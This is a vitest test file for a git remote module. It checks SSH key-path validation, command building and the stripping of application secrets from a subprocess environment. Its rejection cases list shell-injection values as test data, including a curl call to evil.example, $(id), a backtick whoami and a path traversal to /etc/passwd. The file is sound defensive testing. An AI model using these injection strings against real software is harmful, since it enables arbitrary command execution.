import { buildSshCommand, isPrivateKeyPath, safeGitEnv } from '@/backend/modules/git/remote';
import { describe, expect, it } from 'vitest';

describe('SSH credential handling', () => {
  it('accepts ordinary absolute and home-relative key paths', () => {
    expect(isPrivateKeyPath('/home/jerry/.ssh/id_ed25519')).toBe(true);
    expect(isPrivateKeyPath('~/.ssh/id_rsa')).toBe(true);
    expect(buildSshCommand('/keys/web-note_id')).toBe(
      "ssh -i '/keys/web-note_id' -o StrictHostKeyChecking=accept-new"
    );
  });

  it.each([
    '/tmp/key; touch /tmp/pwned',
    '/tmp/key && curl evil.example',
    '/tmp/$(id)',
    '/tmp/`whoami`',
    "/tmp/key' ; id #",
    '/tmp/key with space',
    'relative/key',
    '/tmp/../etc/passwd',
    '/tmp/key\nid',
  ])('rejects shell-injection credential %j', (credential) => {
    expect(isPrivateKeyPath(credential)).toBe(false);
    expect(() => buildSshCommand(credential)).toThrow();
  });

  it('does not pass application secrets to the git subprocess', () => {
    const env = safeGitEnv(
      { GIT_SSH_COMMAND: 'ssh -i /key' },
      {
        PATH: '/usr/bin',
        HOME: '/home/jerry',
        MASTER_ENCRYPTION_KEY: 'must-not-leak',
        SESSION_SECRET: 'must-not-leak',
        DATABASE_URL: 'file:/secret.db',
        OPENAI_API_KEY: 'must-not-leak',
        HTTPS_PROXY: 'http://proxy:8080',
      }
    );
    expect(env.PATH).toBe('/usr/bin');
    expect(env.GIT_SSH_COMMAND).toBe('ssh -i /key');
    expect(JSON.stringify(env)).not.toContain('must-not-leak');
    expect(env.DATABASE_URL).toBeUndefined();
  });
});
